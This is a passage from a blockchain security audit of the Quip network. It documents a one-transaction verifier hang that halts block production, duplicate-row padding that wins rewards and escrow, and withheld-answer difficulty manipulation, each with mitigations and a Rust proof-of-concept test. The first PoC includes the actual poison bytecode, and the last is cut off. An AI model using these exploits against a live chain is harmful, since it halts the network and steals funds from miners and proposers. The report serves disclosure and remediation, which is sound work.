Any funded account can stop block production and finality for the entire network with one transaction that is never charged. The chain stays halted until validators coordinate a patched node or runtime outside the chain, and the attacker can restart the halt at once with a new encoding of the same program.

#### Mitigation

- Fix the merge rule so that `Unset` merged with a concrete type returns that type ([register.rs#L134](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/register.rs#L134)). The merge then becomes a proper semilattice, so `solve` always terminates, and every program above finishes in milliseconds.

```diff
-        (T::Unset, _) | (_, T::Unset) => T::Any,
+        (T::Unset, x) | (x, T::Unset) => x,
```

- Add a step budget to `solve` ([solver.rs#L118-L146](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/solver.rs#L118-L146)) sized to the weight `store_program` charges, and reject the program with a verifier error when it runs out.
- Ship the fix in both `xqvm` 0.4.0, used by `pallet-xqvm`, and 0.5.0, used by the compute mempool, and replace the unit test that pins the old row ([register.rs#L398-L405](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/register.rs#L398-L405)).
- Until the upgrade is enacted, nodes must keep `Xqvm::store_program` (pallet 8, call 0) out of their pools and blocks, including copies wrapped in `Utility`, `Proxy` or `Multisig` calls ([lib.rs#L1719-1726](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/runtime/src/lib.rs#L1719-1726)).
- Public RPC must refuse `state_call` for `BlockBuilder_apply_extrinsic`, because `state_call` runs the runtime stored at whatever block the caller names, including blocks from before the fix ([call\_executor.rs#L108-L115](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/service/src/client/call_executor.rs#L108-L115)).

#### Proof of Concept

The test below goes at the end of `runtime/tests/signing_fixture.rs` at commit `962ea17` and runs the compiled runtime through `sc_executor::WasmExecutor`, the executor the node uses. A fresh account holding 0.1 QUIP signs `Xqvm::store_program` with the 24-byte program, and the node's pool check accepts it for gossip with a lifetime that never ends. An honest upload through the same block-building calls finishes in about 60 ms and pays a 0.0013 QUIP fee, while building block 1 with the attack transaction still has not returned after 520 s, longer than the node's 516 s maximum proposal window (86 six-second slots without a block). Afterwards the attacker's balance and nonce are unchanged and the same bytes still validate. Run it with `WASM_BUILD_TOOLCHAIN=1.95.0 cargo test -p quip-protocol-runtime --test signing_fixture test_POC_RegisterMeetVerifierHaltsBlockProduction -- --nocapture`, which takes about nine minutes, most of it the timed wait.

```rust
/// One signed `Xqvm::store_program` from an ordinary account, carrying a
/// 24-byte program, stops block production.
///
/// The test runs the compiled Wasm runtime through `sc_executor::WasmExecutor`,
/// the executor the node uses, and makes the node's own runtime calls: the
/// transaction pool's `TaggedTransactionQueue_validate_transaction`, then the
/// block builder's `Core_initialize_block` and `BlockBuilder_apply_extrinsic`.
#[test]
#[allow(non_snake_case)]
fn test_POC_RegisterMeetVerifierHaltsBlockProduction() {
    use codec::{Decode, Encode};
    use quip_protocol_runtime::{
        native_tx_extension, AccountId, Address, Balance, Header, Runtime, RuntimeCall, Signature,
        SignedPayload, TxExtension, UncheckedExtrinsic, SLOT_DURATION, UNIT, WASM_BINARY,
    };
    use quip_transaction_crypto::{account_id_from_public, HybridPair, HybridTxSignature};
    use sc_executor::WasmExecutor;
    use sp_consensus_babe::{
        digests::{PreDigest, SecondaryPlainPreDigest},
        Slot, BABE_ENGINE_ID,
    };
    use sp_core::{
        traits::{CallContext, CodeExecutor, RuntimeCode, WrappedRuntimeCode},
        Pair as _, H256,
    };
    use sp_io::{SubstrateHostFunctions, TestExternalities};
    use sp_runtime::{
        generic,
        traits::{BlakeTwo256, Hash as _, Header as _},
        transaction_validity::{TransactionSource, TransactionValidity},
        ApplyExtrinsicResult, Digest, DigestItem,
    };
    use std::{
        sync::{mpsc, Arc},
        thread,
        time::{Duration, Instant},
    };

    // The longest the node ever lets one block proposal run: 6 s slots with a
    // 2/3 proposal share (4 s), plus slot lenience capped at 2^7 slots (512 s).
    const MAX_PROPOSAL_WINDOW: Duration = Duration::from_secs(516);

    // One runtime API call, made the way the node makes it.
    fn call(
        executor: &WasmExecutor<SubstrateHostFunctions>,
        state: &mut TestExternalities,
        method: &str,
        data: &[u8],
        context: CallContext,
    ) -> Vec<u8> {
        let wasm = WASM_BINARY.expect("this test needs the Wasm runtime build");
        let fetcher = WrappedRuntimeCode(wasm.into());
        let code = RuntimeCode {
            code_fetcher: &fetcher,
            heap_pages: None,
            hash: sp_core::blake2_256(wasm).to_vec(),
        };
        let (result, native) = executor.call(&mut state.ext(), &code, method, data, context);
        assert!(!native, "{method} must run in Wasm");
        result.unwrap_or_else(|error| panic!("{method} failed: {error}"))
    }

    // Setup: two ordinary accounts with no role. The attacker holds 0.1 QUIP;
    // the honest uploader holds 1 QUIP, enough for the 0.2 QUIP storage deposit.
    const ATTACKER_FUNDS: Balance = UNIT / 10;
    const HONEST_FUNDS: Balance = UNIT;
    let attacker = HybridPair::from_seed_slice(&[0xA7; 32]).expect("valid seed");
    let honest = HybridPair::from_seed_slice(&[0x11; 32]).expect("valid seed");
    let attacker_id = account_id_from_public(&attacker.public());
    let honest_id = account_id_from_public(&honest.public());
    let genesis = RuntimeGenesisConfig {
        balances: pallet_balances::GenesisConfig {
            balances: vec![
                (attacker_id.clone(), ATTACKER_FUNDS),
                (honest_id.clone(), HONEST_FUNDS),
            ],
            ..Default::default()
        },
        ..Default::default()
    }
    .build_storage()
    .expect("genesis builds");

    // Container: magic `XQBC`, version 1, two slot bytes the decoder ignores,
    // code length, CRC-32 of the code, then the code.
    // Attack code: JUMPI1 .1; STOW r0; TARGET; TARGET; TARGET; JUMPI1 .0
    let poison = hex::decode("585142430100000000000934640ace02010b000000000200").unwrap();
    // Control code: HALT
    let benign = hex::decode("5851424301000000000001ff000000ff").unwrap();

    // Sign `Xqvm::store_program` the way a wallet does: immortal era, nonce 0, no tip.
    let sign = |pair: &HybridPair, bytecode: Vec<u8>| -> (UncheckedExtrinsic, H256) {
        TestExternalities::new(genesis.clone()).execute_with(|| {
            let call: RuntimeCall = pallet_xqvm::Call::<Runtime>::store_program {
                bytecode: bytecode.try_into().expect("within MaxProgramSize"),
            }
            .into();
            let tx_extension = native_tx_extension(generic::Era::Immortal, 0, 0);
            let payload =
                SignedPayload::new(call.clone(), tx_extension.clone()).expect("payload builds");
            let signature = payload.using_encoded(|bytes| HybridTxSignature::sign(pair, bytes));
            let signer = Address::Id(account_id_from_public(&pair.public()));
            let extrinsic: UncheckedExtrinsic =
                generic::UncheckedExtrinsic::new_signed(call, signer, signature, tx_extension)
                    .into();
            (extrinsic, frame_system::BlockHash::<Runtime>::get(0))
        })
    };
    let (attack_tx, genesis_hash) = sign(&attacker, poison);
    let (control_tx, _) = sign(&honest, benign.clone());

    // Block 1 as a BABE author starts it: a pre-runtime slot digest, then the
    // timestamp inherent, then transactions from the pool.
    let slot = Slot::from(1u64);
    let pre_digest = PreDigest::SecondaryPlain(SecondaryPlainPreDigest {
        authority_index: 0,
        slot,
    });
    let header = Header::new(
        1,
        H256::zero(),
        H256::zero(),
        genesis_hash,
        Digest {
            logs: vec![DigestItem::PreRuntime(BABE_ENGINE_ID, pre_digest.encode())],
        },
    );
    let timestamp: UncheckedExtrinsic =
        generic::UncheckedExtrinsic::<Address, RuntimeCall, Signature, TxExtension>::new_bare(
            pallet_timestamp::Call::<Runtime>::set {
                now: SLOT_DURATION * u64::from(slot),
            }
            .into(),
        )
        .into();

    let executor = Arc::new(WasmExecutor::<SubstrateHostFunctions>::builder().build());
    let pool_validate = |tx: &UncheckedExtrinsic| -> TransactionValidity {
        let mut parent = TestExternalities::new(genesis.clone());
        let data = (TransactionSource::External, tx, genesis_hash).encode();
        let out = call(
            &executor,
            &mut parent,
            "TaggedTransactionQueue_validate_transaction",
            &data,
            CallContext::Offchain,
        );
        TransactionValidity::decode(&mut &out[..]).expect("decodes")
    };
    let apply = |block: &mut TestExternalities, tx: &UncheckedExtrinsic| -> ApplyExtrinsicResult {
        let out = call(
            &executor,
            block,
            "BlockBuilder_apply_extrinsic",
            &tx.encode(),
            CallContext::Onchain,
        );
        ApplyExtrinsicResult::decode(&mut &out[..]).expect("decodes")
    };
    let account = |state: &mut TestExternalities, who: &AccountId| {
        state.execute_with(|| frame_system::Account::<Runtime>::get(who))
    };

    // Control: an honest upload goes through the same calls at once, pays its
    // fee, has its deposit held and stores the program.
    let mut honest_block = TestExternalities::new(genesis.clone());
    call(
        &executor,
        &mut honest_block,
        "Core_initialize_block",
        &header.encode(),
        CallContext::Onchain,
    );
    assert_eq!(apply(&mut honest_block, &timestamp), Ok(Ok(())));
    let started = Instant::now();
    assert_eq!(apply(&mut honest_block, &control_tx), Ok(Ok(())));
    let control_time = started.elapsed();
    let honest_after = account(&mut honest_block, &honest_id);
    let honest_fee = HONEST_FUNDS - honest_after.data.free - honest_after.data.reserved;
    assert_eq!(honest_after.nonce, 1);
    assert!(honest_fee > 0);
    assert!(honest_block.execute_with(|| {
        pallet_xqvm::Programs::<Runtime>::contains_key(BlakeTwo256::hash(&benign))
    }));
    assert!(control_time < Duration::from_secs(1));

    // 1. Transaction pool: the node admits the attack transaction without
    //    running it, marks it for gossip and keeps it forever (block numbers
    //    are u32, so this longevity never runs out).
    let admitted = pool_validate(&attack_tx).expect("the pool accepts the transaction");
    assert!(admitted.propagate);
    assert!(admitted.longevity > u64::from(u32::MAX));

    // 2. Exploit: the next author builds block 1 with the pooled transaction.
    let (done_tx, done_rx) = mpsc::channel();
    {
        let (executor, genesis, header) = (executor.clone(), genesis.clone(), header.clone());
        let (timestamp, attack_tx) = (timestamp.clone(), attack_tx.clone());
        thread::spawn(move || {
            let mut block = TestExternalities::new(genesis);
            let onchain = CallContext::Onchain;
            call(
                &executor,
                &mut block,
                "Core_initialize_block",
                &header.encode(),
                onchain,
            );
            call(
                &executor,
                &mut block,
                "BlockBuilder_apply_extrinsic",
                &timestamp.encode(),
                onchain,
            );
            let result = call(
                &executor,
                &mut block,
                "BlockBuilder_apply_extrinsic",
                &attack_tx.encode(),
                onchain,
            );
            let _ = done_tx.send(result);
        });
    }
    let started = Instant::now();
    let finished = done_rx.recv_timeout(MAX_PROPOSAL_WINDOW + Duration::from_secs(4));
    let stuck_for = started.elapsed();

    // 3. Impact: block 1 cannot be finished inside the longest window the node
    //    ever allows, so no block is produced and the chain does not advance.
    assert!(finished.is_err(), "block building returned: {finished:?}");
    assert!(stuck_for > MAX_PROPOSAL_WINDOW);

    // The abandoned block never commits, so the next author starts from the
    // same parent: the attacker paid nothing and used no nonce, and the same
    // signed bytes are still valid and still propagated.
    let mut parent = TestExternalities::new(genesis.clone());
    let attacker_after = account(&mut parent, &attacker_id);
    assert_eq!(attacker_after.nonce, 0);
    assert_eq!(attacker_after.data.free, ATTACKER_FUNDS);
    assert_eq!(pool_validate(&attack_tx), Ok(admitted));

    println!(
        "control upload: applied in {control_time:?}, fee {honest_fee} planck\n\
         attack upload: no result after {stuck_for:?} (> {MAX_PROPOSAL_WINDOW:?}), \
         {} six-second slots without a block, attacker paid 0 of {ATTACKER_FUNDS} planck",
        stuck_for.as_secs() / 6
    );
}
```

<a id="w1-004"></a>

### W1-004: Duplicate Rows Satisfy `min_solutions`

| Field | Value |
|---|---|
| Severity | Medium |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `004-duplicate-rows-satisfy-min-solutions.md` |

**Report heading.** Duplicate Rows Satisfy `min_solutions` in PoW Proofs and Compute Orders

#### Summary

Quip's mining check and its compute job check count every submitted row as a separate answer, even when the rows are copies of each other. Any miner can win block rewards with two real answers where five are required. A solver can collect a compute order's full escrowed reward for one or two good answers, and the proposer cannot get a refund.

#### Description

Quip pays for Ising answers in two places: block rewards for PoW proofs in `pallet-quantum-pow`, and escrowed rewards for compute orders in `pallet-quantum-compute-mempool`. Both take a set of spin rows and require a minimum number of good answers.

Quip's developer guide states the intended rule: "a miner cannot pad a submission with twenty copies of the same answer: duplicates collapse to one" ([submit-a-job.md:160](https://github.com/QuipNetwork/developers.quip.network/blob/bd2d2acc5e44535f3685bc8dd485772f83a47205/docs/compute/submit-a-job.md#L160)). Quip's own solver follows that rule and counts only distinct answers before it submits ([validate.rs:347](https://github.com/QuipNetwork/quip-solver/blob/f6bf5bb0e9ee33073dbf31b01de25722238686b4/crates/quip-coordinator/src/validate.rs#L347)). Nothing on chain requires that client, since `submit_proof` accepts a proof from any registered account ([lib.rs:1046-1051](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L1046-1051)).

The chain itself never removes duplicates. In the PoW path, `validate_proof` reports every row under the energy cap as a valid solution (`valid_solution_count: energy_valid_solutions.len() as u32` at [lib.rs:1529](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L1529)). `submit_proof` then compares that raw row count against `min_solutions` ([lib.rs:1117](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L1117)).

The compute mempool makes the same mistake in `do_submit_solution`. It keeps every row under the energy cap ([lib.rs:1373-1393](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L1373-1393)):

```rust
for solution in &transformed_solutions {
    let energy = energy_of_solution_indexed(
        solution.as_slice(),
        h_values,
        edges,
        j_values,
        &topology,
    )
    .map_err(Self::map_validation_error)?;
    if let Some(max_energy) = order.ising_params.max_energy_milli {
        if energy > max_energy {
            continue;
        }
    }

    if energy < best_energy {
        best_energy = energy;
        best_index = valid_solutions.len();
    }
    valid_solutions.push(solution.as_slice().to_vec());
}
```

The kept rows are then counted against the order's `min_solutions` ([lib.rs:1427](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L1427)). Orders without a diversity floor skip the diversity check entirely ([lib.rs:1434](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L1434)). For those orders, one answer repeated `min_solutions` times passes.

A diversity floor does not catch the padding either. `calculate_diversity` averages the distance over every pair of rows ([diversity.rs:55-85](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/crates/quantum-validation/src/diversity.rs#L55-85)). A copied row only adds pairs at distance zero.

In five rows built from two far-apart answers, A, A, B, B, B, six of the ten pairs sit at the maximum distance. That scores 300 out of a possible 500.

The default PoW difficulty requires five valid rows and a diversity of at least 200 ([types.rs:60-65](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/types.rs#L60-65)). Two real answers padded to five rows therefore pass. The winning proof is then paid the block reward in `on_finalize` ([lib.rs:636](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L636)).

In the compute mempool, the first accepted submission starts the order's closing countdown (`order.first_solution_at = Some(now);` at [lib.rs:1471](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L1471)). Honest solvers then have only `block_wait` blocks left to deliver their distinct answers.

A proposer may set `block_wait` to zero, because the only check is `block_wait <= T::MaxBlockWait::get()` ([lib.rs:1152](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L1152)). The padded set then closes the order in its own block. Every later submission fails with `OrderNotOpen`, because the order counts as expired from that block on ([lifecycle.rs:25](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lifecycle.rs#L25)).

At expiry, `claim_reward` pays the escrow to the ranked solver ([lib.rs:681](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L681)). The proposer cannot recover it, because `reclaim_order` requires `solution_count == 0` ([lib.rs:756](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L756)).

Every order that sets both a solution count and an energy cap is exposed. Quip's SDK offers both settings to proposers as per-order options ([order.py:127-128](https://github.com/QuipNetwork/xquad/blob/98bbf276ff0030d3c08b5e000d28ba67c17163e2/xqsa/quip/order.py#L127-L128)).

#### Impact (Medium)

A solver can take the full escrowed reward of any compute order that sets a solution count and an energy cap while delivering one or two distinct answers, and the proposer cannot reclaim it. Any miner can win block rewards with two distinct answers instead of five, taking reward share from miners on Quip's own client and lowering the effective requirement to two for the whole network.

#### Mitigation

- Canonicalize every row under the global spin flip and drop repeats before counting, in both `validate_proof` and `do_submit_solution`, so `min_solutions` counts distinct states.
- Also require a minimum distance between every pair of selected rows, not only a minimum average. Flipping one spin whose neighbours cancel out yields a new row with the same energy, which exact deduplication keeps but which adds almost no diversity.

#### Proof of Concept

The two tests below run on the pallets' own mock runtimes at commit `28e2436`. In the compute mempool test, one good answer sent once is rejected, but the same answer copied four times is accepted as four solutions. An honest solver's four distinct answers are then refused with `OrderNotOpen` in the same block, `reclaim_order` fails, and the attacker collects the full escrow. In the PoW test, two distinct answers are rejected on their own but pass the five-answer, 200-diversity gate once padded to five rows, and the miner is paid the block reward. Append the first test to `pallets/quantum-compute-mempool/src/tests.rs` and the second to `pallets/quantum-pow/src/tests.rs`, then run `cargo test -p pallet-quantum-compute-mempool -p pallet-quantum-pow duplicate_rows`.

```rust
#[test]
fn duplicate_rows_satisfy_min_solutions_in_mempool() {
    new_test_ext().execute_with(|| {
        let spec_id = register_spec();
        // A four-spin ferromagnetic chain. Exactly four distinct answers sit at or below
        // -1_000: all spins aligned, and the three states with a single domain wall.
        let params = crate::types::IsingParams {
            nodes: bounded(vec![0, 1, 2, 3]),
            edges: bounded(vec![(0, 1), (1, 2), (2, 3)]),
            h_values: bounded(vec![0, 0, 0, 0]),
            j_values: bounded(vec![-1_000, -1_000, -1_000]),
            max_energy_milli: Some(-1_000),
            min_diversity_milli: None,
            min_solutions: Some(4),
        };
        // The proposer asks for four good answers and sets block_wait = 0.
        assert_ok!(QuantumComputeMempool::propose_job(
            RuntimeOrigin::signed(1),
            spec_id,
            params,
            100,
            JobMode::Open,
            RewardResolution::SingleBest,
            10,
            0,
            ResultDelivery::OnChainOnly,
        ));
        assert_ok!(QuantumComputeMempool::register_solver(
            RuntimeOrigin::signed(2),
            MinerType::Cpu
        ));
        assert_ok!(QuantumComputeMempool::register_solver(
            RuntimeOrigin::signed(3),
            MinerType::Cpu
        ));

        // Control: the attacker's one good answer on its own is rejected.
        let single: crate::SolutionsOf<Test> = bounded(vec![bounded(vec![1, 1, 1, 1])]);
        assert_noop!(
            QuantumComputeMempool::submit_solution(RuntimeOrigin::signed(2), 0, single)
                .map_err(|error| error.error),
            crate::Error::<Test>::InsufficientSolutions
        );

        // The attacker sends one good answer four times and is accepted as four solutions.
        let padded: crate::SolutionsOf<Test> = bounded(vec![bounded(vec![1, 1, 1, 1]); 4]);
        assert_ok!(QuantumComputeMempool::submit_solution(
            RuntimeOrigin::signed(2),
            0,
            padded
        ));
        assert_eq!(OrderSolutions::<Test>::get(0, 2).unwrap().num_valid, 4);

        // An honest solver's four distinct good answers arrive in the same block and are refused.
        let honest: crate::SolutionsOf<Test> = bounded(vec![
            bounded(vec![1, 1, 1, 1]),
            bounded(vec![1, 1, 1, -1]),
            bounded(vec![1, 1, -1, -1]),
            bounded(vec![1, -1, -1, -1]),
        ]);
        assert_noop!(
            QuantumComputeMempool::submit_solution(RuntimeOrigin::signed(3), 0, honest)
                .map_err(|error| error.error),
            crate::Error::<Test>::OrderNotOpen
        );

        // After expiry the proposer cannot reclaim, and the attacker takes the whole reward.
        run_to_block(2);
        assert_noop!(
            QuantumComputeMempool::reclaim_order(RuntimeOrigin::signed(1), 0),
            crate::Error::<Test>::NoSolutionsAccepted
        );
        assert_ok!(QuantumComputeMempool::claim_reward(
            RuntimeOrigin::signed(4),
            0
        ));
        assert_eq!(Balances::free_balance(2), 1_000_100);
        assert_eq!(Balances::free_balance(1), 999_900);
    });
}
```

```rust
#[test]
fn duplicate_rows_satisfy_min_solutions_in_pow() {
    new_test_ext().execute_with(|| {
        assert_ok!(QuantumPow::register_miner(RuntimeOrigin::signed(1)));
        let (nodes, edges, topology_hash) = registered_topology();

        // Rebuild the Ising instance the chain assigns to miner 1.
        let mut proof = proof_for(1, &nodes, &edges, topology_hash, &[0]);
        let (h, j) = generate_ising_model(
            proof.nonce,
            nodes.as_slice(),
            edges.as_slice(),
            &allowed_h_spec().as_slice(),
            &allowed_j_spec().as_slice(),
        )
        .unwrap();
        let energy = |spins: &[i8]| {
            energy_of_solution(spins, &h, edges.as_slice(), &j, nodes.as_slice()).unwrap()
        };

        // This two-spin puzzle has only two distinct answers up to a global spin flip,
        // so no honest proof can contain five.
        let a = [1i8, 1];
        let b = [1i8, -1];

        // The default difficulty's count and diversity floors, with a cap both answers clear.
        set_difficulty_default(DifficultyConfig {
            min_solutions: 5,
            max_energy_milli: energy(&a).max(energy(&b)) + 1,
            min_diversity_milli: 200,
        });

        // Control: the same two answers without padding are rejected.
        let mut unpadded = proof.clone();
        unpadded.solutions = bounded::<_, MaxSolutions>(vec![pack_spins(&a), pack_spins(&b)]);
        assert_noop!(
            QuantumPow::submit_proof(RuntimeOrigin::signed(1), unpadded),
            crate::Error::<Test>::InsufficientSolutions
        );

        // Two real answers padded to five rows: A, A, B, B, B.
        proof.solutions = bounded::<_, MaxSolutions>(vec![
            pack_spins(&a),
            pack_spins(&a),
            pack_spins(&b),
            pack_spins(&b),
            pack_spins(&b),
        ]);
        let balance_before = Balances::free_balance(1);
        assert_ok!(QuantumPow::submit_proof(RuntimeOrigin::signed(1), proof));
        QuantumPow::on_finalize(System::block_number());

        // The miner is paid the block reward for a proof with two distinct answers.
        assert_eq!(Balances::free_balance(1), balance_before + 50);
    });
}
```

<a id="w1-005"></a>

### W1-005: A miner can keep PoW difficulty artifically low by hiding its best answers

| Field | Value |
|---|---|
| Severity | Medium |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `005-a-miner-can-keep-pow-difficulty-artifically-low-by-hiding-it.md` |

A miner can keep PoW difficulty artifically low by hiding its best answers

#### Summary

Quip's mining difficulty only gets harder by about as much as the winning answer beats the bar, and the miner picks which answer to show. A strong miner can show answers that barely pass and hide better ones, so the bar barely moves and it wins about 27% of blocks instead of the intended 1%. That pays it about 27 times more from the protocol's mining reward pot than the design allows.

#### Description

Quip pays 1 QUIP from its Ising mining pot for every block won by a mining proof. A difficulty controller sets the energy bar each proof must beat, and it aims for one win every 100 blocks ([mod.rs:625-628](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L625-628)).

That rate is the controller's whole job. Even a miner that wins every round should win about one block in a hundred.

After each win, `adjust_on_proof` hardens the bar toward the winning energy ([difficulty.rs:232-246](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/difficulty.rs#L232-246)). The step is a fraction of the gap between the bar and that energy, at least one unit, at most 2.5% of the curve span, and never more than the gap itself:

```rust
let gap = active.max_energy_milli.saturating_sub(winning_energy_milli);
let geometric = libm::round(gap as f64 * f64::from(rate_milli) / 1000.0) as i64;
let delta = geometric
    .max(MIN_ENERGY_DELTA_MILLI)
    .min(max_hardening_delta(curve))
    .min(gap);
```

The winning energy is just the lowest row the miner chose to send ([lib.rs:1491-1506](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L1491-1506)). Nothing ties it to the best answer the miner actually found.

Dumbing an answer down is easy. Flipping one spin changes the energy by a fixed step ([energy.rs:48](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/crates/quantum-validation/src/energy.rs#L48)), so a miner can walk a good solution up to the first value under the bar in a few flips. On the live Aglais topology (zero field, couplings of plus or minus one, an even number of edges) every energy is a multiple of 2,000 milli.

So the weakest passing answer leaves a gap of at most 2,000, and the bar moves only 700 to 1,300 per win. An honest miner that shows its best answer moves the bar up to 24,368 per win, the cap for the live curve.

When the bar reaches the miner's real limit, the miner stops submitting. After 100 quiet blocks, decay eases the bar by about 4.9% of its distance to the easy end per 100 blocks ([difficulty.rs:161-180](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/difficulty.rs#L161-180)). After about 700 quiet blocks the bar sits about 254,000 milli above the miner's limit, and the miner wins roughly 254 blocks in a row walking it back down.

| Same miner, same hardware      | Wins per day | Share of blocks |
| ------------------------------ | ------------ | --------------- |
| Shows its best answer          | 142          | 0.99%           |
| Shows answers that barely pass | 3,825        | 26.6%           |

The extra wins do not come from better hardware. They come from the miner understating what it found, so the controller never learns how strong the miner really is.

The miner has to out-solve everyone else by some margin, because a rival that clears the raised bar wins and resets it. The margin can be small: an edge of 50,000 milli, about 0.35% of the energy, already yields about 20% of blocks.

Regardless, the system must defend against a slightly more consistent or powerful miner manipulating the difficulty.

#### Impact (Medium)

A miner that out-solves the rest of the network wins about 27% of blocks instead of the 1% target, taking about 3,700 extra QUIP per day (1.34M per year, 9% of the 15M Ising allocation) from the protocol's mining pot.

#### Mitigation

- Size each win's hardening step from how fast the win came, for example a fraction of the curve span picked by the existing elapsed-block rate band, and drop the dependency on the revealed energy in [difficulty.rs:238-242](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/difficulty.rs#L238-242).
- This is how Bitcoin retargets: it reads block times only and never cares how far below the target a hash landed, so understating work gains nothing.

#### Proof of Concept

The patch below adds one test to `pallets/quantum-pow/src/tests.rs` at commit `28e2436`. Phase 1 runs real `submit_proof` and `on_finalize` calls: the same miner, holding its best row, reveals either that row or a worse one, both are accepted and paid the same reward, and the bar hardens by 1,000 for the honest reveal but by 1 milli for the withheld one.

Phase 2 runs one day of blocks through the same `current_difficulty` and `adjust_on_proof` calls that `on_finalize` makes, with the live Aglais curve and production constants, and the same miner wins 142 blocks honestly but 3,825 when it withholds. Phase 2 calls those functions directly because the mock uses a 20-block epoch instead of the runtime's 100. Apply with `git apply poc.patch` from the repository root, then run `cargo test -p pallet-quantum-pow --lib poc_withheld_reveal -- --nocapture`.

```diff
diff --git a/pallets/quantum-pow/src/tests.rs b/pallets/quantum-pow/src/tests.rs
index f37238e..e11b8c2 100644
--- a/pallets/quantum-pow/src/tests.rs
+++ b/pallets/quantum-pow/src/tests.rs
@@ -3666,3 +3666,206 @@ fn target_proof_blocks_gates_decay() {
         );
     });
 }
+
+// PoC: the hardening step after a win depends on the energy the winner chooses
+// to reveal, so a miner that hides its better rows keeps the bar easy and wins
+// far more often than the 100-block target allows.
+//
+// Phase 1 runs the real `submit_proof` and `on_finalize` path on the mock: the
+// same miner, holding the same best solution, reveals either that solution or
+// a worse row just under the bar. Both are accepted and paid the same reward,
+// and the bar moves only by the revealed gap.
+//
+// Phase 2 measures the damage at production scale. It runs one day of blocks
+// through the same `current_difficulty` / `adjust_on_proof` calls that
+// `on_finalize` makes, with the runtime's constants (target 100, epoch 100;
+// `runtime/src/configs/mod.rs:617,628`) and the exact live Aglais curve
+// (4,577 nodes, 41,514 edges, h = {0}, J = {±1000}, c = 0.700/0.725/0.750).
+// The miner's capability is fixed: each block it can reach energy FLOOR (the
+// calibrated hard bound). Honest play reveals FLOOR; the attacker reveals the
+// weakest passing lattice energy, and sits out between cascades so decay can
+// ease the bar back up. The mock's EpochLength is 20, not 100, which is why
+// phase 2 calls the controller functions directly instead of the mock hooks.
+#[test]
+fn poc_withheld_reveal_cheeses_difficulty_and_multiplies_qblock_payouts() {
+    use codec::Encode;
+
+    // ---------------- Phase 1: real extrinsic path ----------------
+    let salt: [u8; 32] = {
+        let mut s = [0u8; 32];
+        s[..4].copy_from_slice(b"salt"); // the salt `proof_for` uses
+        s
+    };
+    let run = |withhold: bool| {
+        new_test_ext().execute_with(|| {
+            assert_ok!(QuantumPow::register_miner(RuntimeOrigin::signed(1)));
+            let (nodes, edges, topology_hash) = registered_topology();
+
+            // The miner solves its instance completely (2 spins, brute force),
+            // so it holds the true best row whichever row it reveals.
+            let nonce = derive_nonce(
+                &LastProofBlockHash::<Test>::get().0,
+                &QuantumPow::account_to_bytes(&1),
+                &salt,
+            );
+            let (h, j) = generate_ising_model(
+                nonce,
+                nodes.as_slice(),
+                edges.as_slice(),
+                &allowed_h_spec().as_slice(),
+                &allowed_j_spec().as_slice(),
+            )
+            .unwrap();
+            let mut energies: Vec<i64> = [[-1i8, -1], [-1, 1], [1, -1], [1, 1]]
+                .iter()
+                .map(|s| {
+                    energy_of_solution(s, &h, edges.as_slice(), &j, nodes.as_slice()).unwrap()
+                })
+                .collect();
+            energies.sort(); // same order as `proof_for`'s row indexes
+            let best = energies[0];
+            let weaker = energies
+                .iter()
+                .position(|&e| e > best)
+                .expect("a strictly worse row exists");
+
+            // Bar sits 1 milli above the weaker row, so both rows clear it.
+            let bar = energies[weaker] + 1;
